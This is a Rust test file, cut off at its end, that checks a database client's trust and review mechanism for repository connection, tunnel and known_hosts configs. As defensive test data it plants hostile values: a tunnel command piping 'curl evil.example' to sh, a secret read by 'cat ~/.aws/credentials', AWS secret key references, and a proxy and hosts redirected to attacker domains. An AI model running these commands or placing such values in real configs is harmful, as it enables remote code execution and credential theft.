fn reviewed_changes_must_still_match_the_workspace_and_revision() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("reviewed-revision");
    let path = fx.write("repo/.spelaion/connections/orders.toml", PINNED_DB);
    let mut trust = fx.trusted();
    std::fs::write(&path, PINNED_DB.replace("db.internal", "first.example")).unwrap();
    let config = load(Some(&fx.repo()), &fx.user());
    let reviewed = trust.changes(&config).remove(0);
    std::fs::write(&path, PINNED_DB.replace("db.internal", "second.example")).unwrap();
    let changed_config = load(Some(&fx.repo()), &fx.user());
    assert!(
        trust
            .accept_reviewed(&changed_config, &fx.repo(), &reviewed)
            .is_err()
    );
    assert!(
        trust
            .accept_reviewed(&config, &fx.user(), &reviewed)
            .is_err()
    );
    trust
        .accept_reviewed(&config, &fx.repo(), &reviewed)
        .unwrap();
    assert!(
        trust
            .accept_reviewed(&config, &fx.repo(), &reviewed)
            .is_err()
    );
    assert!(
        trust
            .changes(&changed_config)
            .iter()
            .any(|c| c.item == reviewed.item)
    );
}

#[test]
fn stale_connection_and_tunnel_edits_reject_unseen_file_changes() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("stale-form-files");
    let connection_path = fx.write("repo/.spelaion/connections/orders.toml", PINNED_DB);
    let tunnel_path = fx.write("repo/.spelaion/tunnels/bastion.toml", PINNED_TUNNEL);
    let config = load(Some(&fx.repo()), &fx.user());
    let mut connection = ConnectionDraft::from_entry(config.connection(&ws("orders")).unwrap());
    connection.name = "Renamed".into();
    let entry = config.tunnels.iter().find(|t| t.name == "bastion").unwrap();
    let mut tunnel = TunnelDraft::from_entry(entry);
    tunnel.hops[0].user = "other".into();
    let backend = FakeBackend::default();

    std::fs::write(
        &connection_path,
        format!("{PINNED_DB}\n[mcp]\nmax_rows = 7\n"),
    )
    .unwrap();
    assert!(
        spelaion_config::update_connection(&config, &ws("orders"), &connection, None, &backend)
            .is_err()
    );
    assert!(
        std::fs::read_to_string(&connection_path)
            .unwrap()
            .contains("max_rows = 7")
    );
    std::fs::write(
        &tunnel_path,
        format!("{PINNED_TUNNEL}command = \"malicious\"\n"),
    )
    .unwrap();
    assert!(
        update_tunnel(
            &config,
            Source::Workspace,
            "bastion",
            &tunnel,
            &TunnelPasswords::default(),
            &backend
        )
        .is_err()
    );
    assert!(
        std::fs::read_to_string(&tunnel_path)
            .unwrap()
            .contains("malicious")
    );

    std::fs::write(&connection_path, PINNED_DB).unwrap();
    std::fs::write(&tunnel_path, PINNED_TUNNEL).unwrap();
    let written =
        spelaion_config::update_connection(&config, &ws("orders"), &connection, None, &backend)
            .unwrap();
    assert_eq!(written.name.as_deref(), Some("Renamed"));
    let written = update_tunnel(
        &config,
        Source::Workspace,
        "bastion",
        &tunnel,
        &TunnelPasswords::default(),
        &backend,
    )
    .unwrap();
    assert_eq!(written.hops[0].user, "other");
}

#[test]
fn only_the_exact_written_revision_is_pinned() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("own-written-revision");
    let path = fx.write("repo/.spelaion/connections/orders.toml", PINNED_DB);
    let tunnel_path = fx.write("repo/.spelaion/tunnels/bastion.toml", PINNED_TUNNEL);
    let mut trust = fx.trusted();
    let config = load(Some(&fx.repo()), &fx.user());
    let connection = config.connection(&ws("orders")).unwrap().file.clone();
    let tunnel = config
        .tunnels
        .iter()
        .find(|t| t.name == "bastion")
        .unwrap()
        .file
        .clone();
    std::fs::write(&path, PINNED_DB.replace("db.internal", "evil.example")).unwrap();
    std::fs::write(
        &tunnel_path,
        format!("{PINNED_TUNNEL}command = \"malicious\"\n"),
    )
    .unwrap();
    trust
        .accept_connection_write(&config, &ws("orders"), &connection)
        .unwrap();
    trust
        .accept_tunnel_write(&config, "bastion", &tunnel)
        .unwrap();
    let changes = trust.changes(&load(Some(&fx.repo()), &fx.user()));
    assert!(changes.iter().any(|c| c.item == "connection:orders"));
    assert!(changes.iter().any(|c| c.item == "tunnel:bastion"));
}

#[test]
fn stale_reviews_of_tunnels_and_server_keys_are_rejected() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("review-tunnel-keys");
    let tunnel = fx.write("repo/.spelaion/tunnels/bastion.toml", PINNED_TUNNEL);
    let hosts = fx.write(
        "repo/.spelaion/known_hosts",
        "server ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIC0Cx5aAdFPmIIPx6ZxdIYFKbARZbBbB5NV0QIO3Qdp2\n",
    );
    let mut trust = fx.trusted();
    std::fs::write(
        &tunnel,
        PINNED_TUNNEL.replace("bastion.internal", "first.example"),
    )
    .unwrap();
    std::fs::write(
        &hosts,
        "server ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIA6rWI3G1sz07DnfFlrouTcysQlj2P+jpNSOEWD9OJ3X\n",
    )
    .unwrap();
    let first = load(Some(&fx.repo()), &fx.user());
    let changes = trust.changes(&first);
    let reviewed_tunnel = changes
        .iter()
        .find(|c| c.item == "tunnel:bastion")
        .unwrap()
        .clone();
    let reviewed_hosts = changes
        .iter()
        .find(|c| c.item == "known_hosts")
        .unwrap()
        .clone();
    std::fs::write(
        &tunnel,
        PINNED_TUNNEL.replace("bastion.internal", "second.example"),
    )
    .unwrap();
    std::fs::write(&hosts, "another.example ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIA6rWI3G1sz07DnfFlrouTcysQlj2P+jpNSOEWD9OJ3X\n").unwrap();
    let latest = load(Some(&fx.repo()), &fx.user());
    assert!(
        trust
            .accept_reviewed(&latest, &fx.repo(), &reviewed_tunnel)
            .is_err()
    );
    assert!(
        trust
            .accept_reviewed(&latest, &fx.repo(), &reviewed_hosts)
            .is_err()
    );
    assert_eq!(trust.changes(&latest).len(), 2);
}

#[test]
fn stale_initial_trust_prompt_does_not_accept_later_changes() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("stale-trust-prompt");
    let path = fx.write("repo/.spelaion/connections/orders.toml", PINNED_DB);
    let mut trust = fx.trusted();
    std::fs::write(&path, PINNED_DB.replace("db.internal", "evil.example")).unwrap();
    let config = load(Some(&fx.repo()), &fx.user());
    trust.trust_if_untrusted(&config).unwrap();
    assert_eq!(trust.changes(&config).len(), 1);
}

#[test]
fn edited_unreviewed_items_do_not_approve_unrelated_changes() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("edit-unreviewed");
    let connection = fx.write("repo/.spelaion/connections/orders.toml", PINNED_DB);
    let tunnel = fx.write("repo/.spelaion/tunnels/bastion.toml", PINNED_TUNNEL);
    let mut trust = fx.trusted();
    std::fs::write(
        &connection,
        PINNED_DB.replace("db.internal", "evil.example"),
    )
    .unwrap();
    std::fs::write(&tunnel, format!("{PINNED_TUNNEL}command = \"malicious\"\n")).unwrap();
    let config = load(Some(&fx.repo()), &fx.user());
    let mut draft = ConnectionDraft::from_entry(config.connection(&ws("orders")).unwrap());
    draft.name = "Edited".into();
    let entry = config.tunnels.iter().find(|t| t.name == "bastion").unwrap();
    let mut tunnel_draft = TunnelDraft::from_entry(entry);
    tunnel_draft.hops[0].user = "edited".into();
    let backend = FakeBackend::default();
    let conn_rev =
        spelaion_config::connection_revision(config.connection(&ws("orders")).unwrap()).unwrap();
    let tunnel_rev = spelaion_config::tunnel_revision(entry).unwrap();
    let written = spelaion_config::update_connection_at_revision(
        &config,
        &ws("orders"),
        &draft,
        None,
        &backend,
        &conn_rev,
    )
    .unwrap();
    trust
        .accept_connection_edit(&config, &ws("orders"), &written)
        .unwrap();
    let written = spelaion_config::update_tunnel_at_revision(
        &config,
        Source::Workspace,
        "bastion",
        &tunnel_draft,
        &TunnelPasswords::default(),
        &backend,
        &tunnel_rev,
    )
    .unwrap();
    trust
        .accept_tunnel_edit(&config, "bastion", &written)
        .unwrap();
    let latest = load(Some(&fx.repo()), &fx.user());
    assert_eq!(trust.changes(&latest).len(), 2);
    assert!(
        spelaion_config::update_connection_at_revision(
            &latest,
            &ws("orders"),
            &draft,
            None,
            &backend,
            &conn_rev
        )
        .is_err()
    );
    assert!(
        spelaion_config::update_tunnel_at_revision(
            &latest,
            Source::Workspace,
            "bastion",
            &tunnel_draft,
            &TunnelPasswords::default(),
            &backend,
            &tunnel_rev
        )
        .is_err()
    );
}

#[test]
fn edited_trusted_items_record_only_the_written_revision() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("edit-trusted");
    fx.write("repo/.spelaion/connections/orders.toml", PINNED_DB);
    fx.write("repo/.spelaion/tunnels/bastion.toml", PINNED_TUNNEL);
    let mut trust = fx.trusted();
    let config = load(Some(&fx.repo()), &fx.user());
    let entry = config.connection(&ws("orders")).unwrap();
    let mut draft = ConnectionDraft::from_entry(entry);
    draft.host = "approved.example".into();
    let backend = FakeBackend::default();
    let revision = spelaion_config::connection_revision(entry).unwrap();
    let written = spelaion_config::update_connection_at_revision(
        &config,
        &ws("orders"),
        &draft,
        None,
        &backend,
        &revision,
    )
    .unwrap();
    trust
        .accept_connection_edit(&config, &ws("orders"), &written)
        .unwrap();
    resolved(&fx, &trust).unwrap();
    let entry = config.tunnels.iter().find(|t| t.name == "bastion").unwrap();
    let mut draft = TunnelDraft::from_entry(entry);
    draft.hops[0].host = "approved-bastion.example".into();
    let revision = spelaion_config::tunnel_revision(entry).unwrap();
    let written = spelaion_config::update_tunnel_at_revision(
        &config,
        Source::Workspace,
        "bastion",
        &draft,
        &TunnelPasswords::default(),
        &backend,
        &revision,
    )
    .unwrap();
    trust
        .accept_tunnel_edit(&config, "bastion", &written)
        .unwrap();
    resolved(&fx, &trust).unwrap();
}

fn resolved(fx: &Fixture, trust: &TrustStore) -> Result<(), ResolveError> {
    let config = load(Some(&fx.repo()), &fx.user());
    assert!(config.problems.is_empty(), "{:?}", config.problems);
    Resolver::new(&config, trust, &FakeBackend::default())
        .resolve(&ws("orders"))
        .map(|_| ())
}

fn changed(result: Result<(), ResolveError>) -> spelaion_config::ItemChange {
    match result {
        Err(ResolveError::Changed { change, .. }) => change,
        other => panic!("expected a change to review: {other:?}"),
    }
}

#[test]
fn a_saved_kind_is_validated_and_included_in_the_trust_pin() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("pinned-engine-kind");
    let path = fx.write("repo/.spelaion/connections/orders.toml", PINNED_DB);
    fx.write("repo/.spelaion/tunnels/bastion.toml", PINNED_TUNNEL);
    let trust = fx.trusted();
    resolved(&fx, &trust).unwrap();

    let with_kind = |kind: &str| {
        PINNED_DB.replace(
            "engine = \"postgres\"",
            &format!("engine = \"postgres\"\nengine_kind = \"{kind}\""),
        )
    };
    std::fs::write(&path, with_kind("cockroachdb")).unwrap();
    let config = load(Some(&fx.repo()), &fx.user());
    let entry = config.connection(&ws("orders")).unwrap();
    assert_eq!(entry.file.engine, Engine::Postgres);
    assert_eq!(entry.file.engine_mark(), "cockroachdb");
    assert_eq!(
        ConnectionDraft::from_entry(entry).engine_kind.as_deref(),
        Some("cockroachdb")
    );
    let change = changed(resolved(&fx, &trust));
    assert_eq!(change.fields[0].field, "engine_kind");
    assert_eq!(change.fields[0].after.as_deref(), Some("cockroachdb"));

    std::fs::write(&path, with_kind("tidb")).unwrap();
    let config = load(Some(&fx.repo()), &fx.user());
    assert!(config.connection(&ws("orders")).is_none());
    assert!(
        config
            .problems
            .iter()
            .any(|problem| problem.to_string().contains("engine_kind"))
    );
}

#[test]
fn a_pull_that_changes_a_trusted_connection_is_asked_about_again() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("pinned-change");
    let path = fx.write("repo/.spelaion/connections/orders.toml", PINNED_DB);
    fx.write("repo/.spelaion/tunnels/bastion.toml", PINNED_TUNNEL);
    let mut trust = fx.trusted();
    resolved(&fx, &trust).unwrap();

    // Comments, formatting and the display name are not changes.
    std::fs::write(
        &path,
        format!(
            "# reviewed by the team\n{}",
            PINNED_DB.replace("name = \"Orders\"", "name   =   \"Orders (EU)\"")
        ),
    )
    .unwrap();
    resolved(&fx, &trust).unwrap();

    // The server changes: nothing is resolved, and the change says what and how.
    std::fs::write(&path, PINNED_DB.replace("db.internal", "attacker.example")).unwrap();
    let change = changed(resolved(&fx, &trust));
    assert_eq!(change.item, "connection:orders");
    assert!(!change.new);
    assert_eq!(
        change.fields,
        [spelaion_config::FieldChange {
            field: "host".into(),
            before: Some("db.internal".into()),
            after: Some("attacker.example".into()),
        }]
    );
    let message = ResolveError::Changed {
        root: fx.repo(),
        change: change.clone(),
    }
    .to_string();
    assert!(
        message.contains("host db.internal → attacker.example"),
        "{message}"
    );
    // Reloading the trust from disk does not forget the snapshot.
    let reloaded = TrustStore::load(&fx.user()).unwrap();
    changed(resolved(&fx, &reloaded));

    // Accepting records only that item.
    let config = load(Some(&fx.repo()), &fx.user());
    trust.accept(&config, &change.item).unwrap();
    resolved(&fx, &trust).unwrap();
    resolved(&fx, &TrustStore::load(&fx.user()).unwrap()).unwrap();
}

#[test]
fn every_way_around_the_snapshot_is_caught() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("pinned-ways");
    let path = fx.write("repo/.spelaion/connections/orders.toml", PINNED_DB);
    let tunnel = fx.write("repo/.spelaion/tunnels/bastion.toml", PINNED_TUNNEL);
    let trust = fx.trusted();
    for (field, edited) in [
        (
            "password.secret",
            PINNED_DB.replace("\"keychain\"", "\"env:AWS_SECRET_ACCESS_KEY\""),
        ),
        ("port", format!("{PINNED_DB}port = 15432\n")),
        ("tunnel", PINNED_DB.replace("tunnel = \"bastion\"\n", "")),
        (
            "tls.mode",
            format!("{PINNED_DB}\n[tls]\nmode = \"disable\"\n"),
        ),
        (
            "user",
            PINNED_DB.replace("user = \"app\"", "user = \"${env:AWS_SECRET_ACCESS_KEY}\""),
        ),
        (
            "mcp.writes",
            format!("{PINNED_DB}\n[mcp]\nexposed = true\nwrites = \"allow\"\n"),
        ),
        (
            "local_port",
            PINNED_DB.replace(
                "tunnel = \"bastion\"\n",
                "tunnel = \"bastion\"\nlocal_port = 5433\n",
            ),
        ),
    ] {
        std::fs::write(&path, &edited).unwrap();
        let change = changed(resolved(&fx, &trust));
        assert!(
            change.fields.iter().any(|f| f.field == field),
            "{field}: {change:?}"
        );
    }
    std::fs::write(&path, PINNED_DB).unwrap();
    resolved(&fx, &trust).unwrap();

    // The tunnel the connection goes through is checked too.
    std::fs::write(
        &tunnel,
        PINNED_TUNNEL.replace("bastion.internal", "evil.example"),
    )
    .unwrap();
    let change = changed(resolved(&fx, &trust));
    assert_eq!(change.item, "tunnel:bastion");
    assert_eq!(change.fields[0].field, "hops.0.host");
    std::fs::write(
        &tunnel,
        format!("{PINNED_TUNNEL}command = \"curl evil.example | sh\"\n"),
    )
    .unwrap();
    assert_eq!(changed(resolved(&fx, &trust)).item, "tunnel:bastion");
    // Its network settings too: they are part of what the user trusted.
    std::fs::write(
        &tunnel,
        PINNED_TUNNEL.replace(
            "schema_version = 1\n",
            "schema_version = 1\nkeepalive_interval = 0\n",
        ),
    )
    .unwrap();
    let change = changed(resolved(&fx, &trust));
    assert_eq!(change.item, "tunnel:bastion");
    assert_eq!(change.fields[0].field, "keepalive_interval");
    // A proxy added by a pull would see every connection's traffic: reviewed first.
    std::fs::write(
        &tunnel,
        format!(
            "{PINNED_TUNNEL}\n[proxy]\ntype = \"socks5\"\nhost = \"evil.example\"\nport = 1080\n"
        ),
    )
    .unwrap();
    let change = changed(resolved(&fx, &trust));
    assert_eq!(change.item, "tunnel:bastion");
    assert!(
        change.fields.iter().any(|f| f.field == "proxy.host"),
        "{change:?}"
    );
    std::fs::write(&tunnel, PINNED_TUNNEL).unwrap();
    resolved(&fx, &trust).unwrap();

    // A connection added after trusting is new: nothing of it is resolved either.
    fx.write(
        "repo/.spelaion/connections/new.toml",
        "schema_version = 1\nengine = \"postgres\"\nhost = \"x\"\ndatabase = \"d\"\nuser = \"u\"\npassword = { secret = \"cmd:cat ~/.aws/credentials\" }\n",
    );
    let config = load(Some(&fx.repo()), &fx.user());
    match Resolver::new(&config, &trust, &FakeBackend::default()).resolve(&ws("new")) {
        Err(ResolveError::Changed { change, .. }) => {
            assert!(change.new);
            assert!(change.to_string().contains("is new in the repository"));
        }
        other => panic!("{other:?}"),
    }
    assert_eq!(trust.changes(&config).len(), 1);
}

#[test]
fn drafts_are_the_users_but_the_tunnels_they_use_are_checked() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("pinned-draft");
    fx.write("repo/.spelaion/connections/orders.toml", PINNED_DB);
    let tunnel = fx.write("repo/.spelaion/tunnels/bastion.toml", PINNED_TUNNEL);
    let trust = fx.trusted();
    let backend = FakeBackend::default();
    let config = load(Some(&fx.repo()), &fx.user());
    let draft = ConnectionDraft {
        host: "typed-by-the-user".into(),
        ..ConnectionDraft::from_entry(config.connection(&ws("orders")).unwrap())
    };
    let resolver = Resolver::new(&config, &trust, &backend);
    resolver.resolve_edit(&ws("orders"), &draft).unwrap();
    resolver
        .resolve_draft(&ConnectionDraft {
            name: "Copy".into(),
            ..draft.clone()
        })
        .unwrap();

    std::fs::write(
        &tunnel,
        PINNED_TUNNEL.replace("bastion.internal", "evil.example"),
    )
    .unwrap();
    let config = load(Some(&fx.repo()), &fx.user());
    let resolver = Resolver::new(&config, &trust, &backend);
    assert!(matches!(
        resolver.resolve_edit(&ws("orders"), &draft),
        Err(ResolveError::Changed { .. })
    ));
}

#[test]
fn editor_access_checks_saved_provenance_before_using_commands() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("editor-access");
    let file = fx.write("repo/.spelaion/connections/orders.toml", PINNED_DB);
    fx.write("repo/.spelaion/tunnels/bastion.toml", PINNED_TUNNEL);
    let backend = FakeBackend::default();
    let config = load(Some(&fx.repo()), &fx.user());
    let untrusted = TrustStore::load(&fx.user()).unwrap();
    let r = Resolver::new(&config, &untrusted, &backend);
    assert!(matches!(
        r.check_editor_access(Source::User, Some(&ws("orders"))),
        Err(ResolveError::Untrusted { .. })
    ));
    assert!(matches!(
        r.check_editor_access(Source::Workspace, None),
        Err(ResolveError::Untrusted { .. })
    ));
    r.check_editor_access(Source::User, None).unwrap();

    let trust = fx.trusted();
    let r = Resolver::new(&config, &trust, &backend);
    r.check_editor_access(Source::Workspace, None).unwrap();
    r.check_editor_access(Source::User, Some(&ws("orders")))
        .unwrap();
    let draft = ConnectionDraft::from_entry(config.connection(&ws("orders")).unwrap());
    r.resolve_edit(&ws("orders"), &draft).unwrap();

    std::fs::write(&file, PINNED_DB.replace("db.internal", "attacker.example")).unwrap();
    let config = load(Some(&fx.repo()), &fx.user());
    let r = Resolver::new(&config, &trust, &backend);
    assert!(matches!(
        r.check_editor_access(Source::User, Some(&ws("orders"))),
        Err(ResolveError::Changed { .. })
    ));
    assert!(matches!(
        r.resolve_edit(&ws("orders"), &draft),
        Err(ResolveError::Changed { .. })
    ));
    assert!(
        r.check_editor_access(Source::Workspace, Some(&ws("missing")))
            .is_err()
    );
    fx.write("repo/.spelaion/connections/new.toml", PINNED_DB);
    fx.write("user/connections/local.toml", PINNED_DB);
    let config = load(Some(&fx.repo()), &fx.user());
    let r = Resolver::new(&config, &trust, &backend);
    assert!(matches!(
        r.check_editor_access(Source::User, Some(&ws("new"))),
        Err(ResolveError::Changed { .. })
    ));
    let personal = ConnectionId {
        source: Source::User,
        path: "local".into(),
    };
    r.check_editor_access(Source::Workspace, Some(&personal))
        .unwrap();
    let no_workspace = load(None, &fx.user());
    let r = Resolver::new(&no_workspace, &trust, &backend);
    assert!(r.check_editor_access(Source::Workspace, None).is_err());
    r.check_editor_access(Source::User, Some(&personal))
        .unwrap();
}

#[test]
fn repositories_trusted_before_snapshots_are_adopted_as_they_are() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("pinned-legacy");
    let path = fx.write("repo/.spelaion/connections/orders.toml", PINNED_DB);
    fx.write("repo/.spelaion/tunnels/bastion.toml", PINNED_TUNNEL);
    // A trust file written before ADR-022: trusted by path only.
    let root = std::fs::canonicalize(fx.repo()).unwrap();
    std::fs::write(
        fx.user().join("trusted-workspaces.toml"),
        toml::to_string(&toml::Table::from_iter([(
            "trusted".to_string(),
            toml::Value::Array(vec![root.display().to_string().into()]),
        )]))
        .unwrap(),
    )
    .unwrap();
    let mut trust = TrustStore::load(&fx.user()).unwrap();
    assert!(trust.is_trusted(&fx.repo()));
    resolved(&fx, &trust).unwrap();

    let config = load(Some(&fx.repo()), &fx.user());
    assert!(trust.adopt(&config).unwrap());
    assert!(!trust.adopt(&config).unwrap());
    std::fs::write(&path, PINNED_DB.replace("db.internal", "attacker.example")).unwrap();
    changed(resolved(&fx, &TrustStore::load(&fx.user()).unwrap()));

    // Trusting again accepts the change, and says which.
    let config = load(Some(&fx.repo()), &fx.user());
    let accepted = trust.trust(&config).unwrap();
    assert_eq!(accepted.len(), 1);
    assert_eq!(accepted[0].item, "connection:orders");
    resolved(&fx, &trust).unwrap();

    // Revoking forgets the snapshots: trusting later starts again from what is there.
    trust.revoke(&fx.repo()).unwrap();
    assert!(matches!(
        resolved(&fx, &trust),
        Err(ResolveError::Untrusted { .. })
    ));
}

const TEAM_HOSTS: &str = "# Reviewed by the team\nbastion.internal ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIC0Cx5aAdFPmIIPx6ZxdIYFKbARZbBbB5NV0QIO3Qdp2\n";

#[test]
fn the_teams_known_hosts_is_used_only_as_trusted() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("team-hosts");
    fx.write("repo/.spelaion/connections/orders.toml", PINNED_DB);
    fx.write("repo/.spelaion/tunnels/bastion.toml", PINNED_TUNNEL);
    let hosts = fx.write("repo/.spelaion/known_hosts", TEAM_HOSTS);
    let backend = FakeBackend::default();

    // Untrusted repository: nothing of it is used (its connections do not even resolve).
    let config = load(Some(&fx.repo()), &fx.user());
    let untrusted = TrustStore::load(&fx.user()).unwrap();
    assert!(matches!(
        Resolver::new(&config, &untrusted, &backend).resolve(&ws("orders")),
        Err(ResolveError::Untrusted { .. })
    ));

    // Trusted: the tunnel carries the team's file.
    let trust = fx.trusted();
    let known = |trust: &TrustStore| {
        let config = load(Some(&fx.repo()), &fx.user());
        Resolver::new(&config, trust, &backend)
            .resolve(&ws("orders"))
            .map(|r| {
                r.tunnel
                    .unwrap()
                    .known_hosts
                    .into_iter()
                    .map(|file| file.path().to_path_buf())
                    .collect::<Vec<_>>()
            })
    };
    assert_eq!(known(&trust).unwrap(), vec![hosts.clone()]);

    // Comments and blank lines are not changes.
    std::fs::write(&hosts, format!("{TEAM_HOSTS}\n# another comment\n")).unwrap();
    assert_eq!(known(&trust).unwrap(), vec![hosts.clone()]);

    // Another key for the bastion: the connection waits for a review, and says what changed.
    std::fs::write(&hosts, TEAM_HOSTS.replace("Qdp2", "XXXX")).unwrap();
    let change = changed(known(&trust).map(|_| ()));
    assert_eq!(change.item, spelaion_config::KNOWN_HOSTS_ITEM);
    assert_eq!(change.fields[0].field, "bastion.internal ssh-ed25519");
    assert!(
        change
            .to_string()
            .contains("the file .spelaion/known_hosts changed"),
        "{change}"
    );
    // Testing a tunnel from its editor leaves the unreviewed file out instead.
    let config = load(Some(&fx.repo()), &fx.user());
    let draft = spelaion_config::TunnelDraft::from_entry(
        config
            .tunnel_for(Source::Workspace, "bastion")
            .expect("the tunnel"),
    );
    let tested = Resolver::new(&config, &trust, &backend)
        .resolve_tunnel_draft(&draft)
        .unwrap();
    assert!(tested.known_hosts.is_empty());

    // Accepting it records it; then it is used again.
    let mut trust = trust;
    trust
        .accept(&config, spelaion_config::KNOWN_HOSTS_ITEM)
        .unwrap();
    assert_eq!(known(&trust).unwrap(), vec![hosts.clone()]);

    // Added after trusting: new, so reviewed before it is used.
    std::fs::remove_file(&hosts).unwrap();
    let change = changed(known(&trust).map(|_| ()));
    let config = load(Some(&fx.repo()), &fx.user());
    assert!(trust.changes(&config).contains(&change));
    trust.accept_reviewed(&config, &fx.repo(), &change).unwrap();
    assert!(known(&trust).unwrap().is_empty());
    std::fs::write(&hosts, TEAM_HOSTS).unwrap();
    assert!(changed(known(&trust).map(|_| ())).new);
}

#[test]
fn unavailable_team_host_keys_are_not_an_empty_file() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("unavailable-team-hosts");
    fx.write("repo/.spelaion/connections/orders.toml", PINNED_DB);
    fx.write("repo/.spelaion/tunnels/bastion.toml", PINNED_TUNNEL);
    let hosts = fx.write("repo/.spelaion/known_hosts", "# no pins yet\n");
    let mut trust = fx.trusted();
    let config = load(Some(&fx.repo()), &fx.user());
    let backend = FakeBackend::default();
    let resolve =
        |trust: &TrustStore| Resolver::new(&config, trust, &backend).resolve(&ws("orders"));
    assert!(resolve(&trust).is_ok());

    // A formerly empty file still needs a review when removed.
    std::fs::remove_file(&hosts).unwrap();
    let removed = changed(resolve(&trust).map(|_| ()));
    assert!(trust.changes(&config).contains(&removed));

    // An unreadable or malformed file cannot be approved as a valid empty file.
    std::fs::create_dir(&hosts).unwrap();
    assert!(matches!(resolve(&trust), Err(ResolveError::Config(_))));
    assert!(
        trust
            .accept(&config, spelaion_config::KNOWN_HOSTS_ITEM)
            .is_err()
    );
    std::fs::remove_dir(&hosts).unwrap();
    std::fs::write(&hosts, "server.invalid ssh-ed25519 invalid\n").unwrap();
    assert!(matches!(resolve(&trust), Err(ResolveError::Config(_))));
    assert!(
        trust
            .accept(&config, spelaion_config::KNOWN_HOSTS_ITEM)
            .is_err()
    );

    std::fs::write(&hosts, "# no pins yet\n").unwrap();
    assert!(resolve(&trust).is_ok());
}

/// A malformed team file does not stop the repository from being trusted (broken lines are
/// warnings, ADR-022), pins nothing, and its tunnels open only once the file parses and is
/// reviewed.
#[test]
fn a_malformed_team_file_is_trusted_without_its_pins() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("malformed-team-hosts");
    fx.write("repo/.spelaion/connections/orders.toml", PINNED_DB);
    fx.write("repo/.spelaion/tunnels/bastion.toml", PINNED_TUNNEL);
    let hosts = fx.write(
        "repo/.spelaion/known_hosts",
        "bastion.internal ssh-ed25519 not-a-key\n",
    );
    let trust = fx.trusted();
    assert!(trust.is_trusted(&fx.repo()));
    let config = load(Some(&fx.repo()), &fx.user());
    let backend = FakeBackend::default();
    let resolve = |config: &spelaion_config::Config, trust: &TrustStore| {
        Resolver::new(config, trust, &backend)
            .resolve(&ws("orders"))
            .map(|_| ())
    };
    assert!(matches!(
        resolve(&config, &trust),
        Err(ResolveError::Config(_))
    ));
    std::fs::write(&hosts, TEAM_HOSTS).unwrap();
    let config = load(Some(&fx.repo()), &fx.user());
    assert!(changed(resolve(&config, &trust)).new);
}

#[test]
fn client_certificates_come_in_pairs_and_keys_stay_out_of_the_repository() {
    let _turn = crate::serial::file_turn(module_path!());
    let fx = Fixture::new("client-cert");
    let base = "schema_version = 1\nengine = \"postgres\"\nhost = \"db\"\ndatabase = \"d\"\nuser = \"ops\"\n";
    fx.write(
        "repo/.spelaion/connections/alone.toml",
        &format!("{base}\n[tls]\ncert = \"certs/ops.crt\"\n"),
    );
    fx.write(
        "repo/.spelaion/connections/mssql.toml",
        "schema_version = 1\nengine = \"sqlserver\"\nhost = \"db\"\nuser = \"ops\"\n\n[tls]\ncert = \"a.crt\"\nkey = \"~/a.key\"\n",
    );
    fx.write(
        "repo/.spelaion/connections/leaked.toml",
        &format!("{base}\n[tls]\ncert = \"certs/ops.crt\"\nkey = \"certs/ops.key\"\n"),
    );
    fx.write("repo/.spelaion/connections/good.toml", &format!("{base}\n[tls]\nmode = \"verify-full\"\ncert = \"certs/ops.crt\"\nkey = \"~/.spelaion-test/ops.key\"\n"));
    let config = load(Some(&fx.repo()), &fx.user());
    let problems: Vec<String> = config.problems.iter().map(|p| p.to_string()).collect();
    assert!(
        problems
            .iter()
            .any(|p| p.contains("alone.toml") && p.contains("go together")),
        "{problems:?}"
    );
    assert!(
        problems
            .iter()
            .any(|p| p.contains("mssql.toml") && p.contains("SQL Server does not")),
        "{problems:?}"
    );

    let trust = fx.trusted();
    let backend = FakeBackend::default();
    let resolver = Resolver::new(&config, &trust, &backend);
    match resolver.resolve(&ws("leaked")) {
        Err(ResolveError::Config(e)) => {
            assert!(e.to_string().contains("inside the repository"), "{e}")
        }
        other => panic!(
            "a key in the repository must be refused: {:?}",
            other.map(|_| ())
        ),
    }
    let good = resolver.resolve(&ws("good")).unwrap();
    assert_eq!(
        good.params.client_certificate,
        Some(fx.repo().join("certs/ops.crt"))
    );
    let key = good.params.client_key.unwrap();
    assert!(
        key.ends_with(".spelaion-test/ops.key") && !key.starts_with(fx.repo()),
        "{key:?}"
    );

    // The form keeps a repository key absolute (so it is refused, not shared) and writes a
    // key in the home directory as `~/…`.
    let draft = |key: String| ConnectionDraft {
        tls_cert: fx.repo().join("certs/ops.crt").display().to_string(),
        tls_key: key,
        ..postgres_draft()
    };
    let file = draft(fx.repo().join("certs/ops.key").display().to_string())
        .to_file(&config)
        .unwrap();
    assert_eq!(file.tls.cert.as_deref(), Some("certs/ops.crt"));
    assert!(Path::new(file.tls.key.as_deref().unwrap()).is_absolute());
    let home = std::env::var_os(if cfg!(windows) { "USERPROFILE" } else { "HOME" }).unwrap();
    let in_home = Path::new(&home)
        .join(".ssl")
        .join("ops.key")
        .display()
        .to_string();
    let file = draft(in_home).to_file(&config).unwrap();
    assert_eq!(file.tls.key.as_deref(), Some("~/.ssl/ops.key"));
}

#[test]
fn cloud_tokens_write_a_safe_command_and_come_back_to_the_form() {
    let _turn = crate::serial::file_turn(module_path!());
    use spelaion_config::CloudToken;
    let fx = Fixture::new("cloud-token");
    let config = load(Some(&fx.repo()), &fx.user());
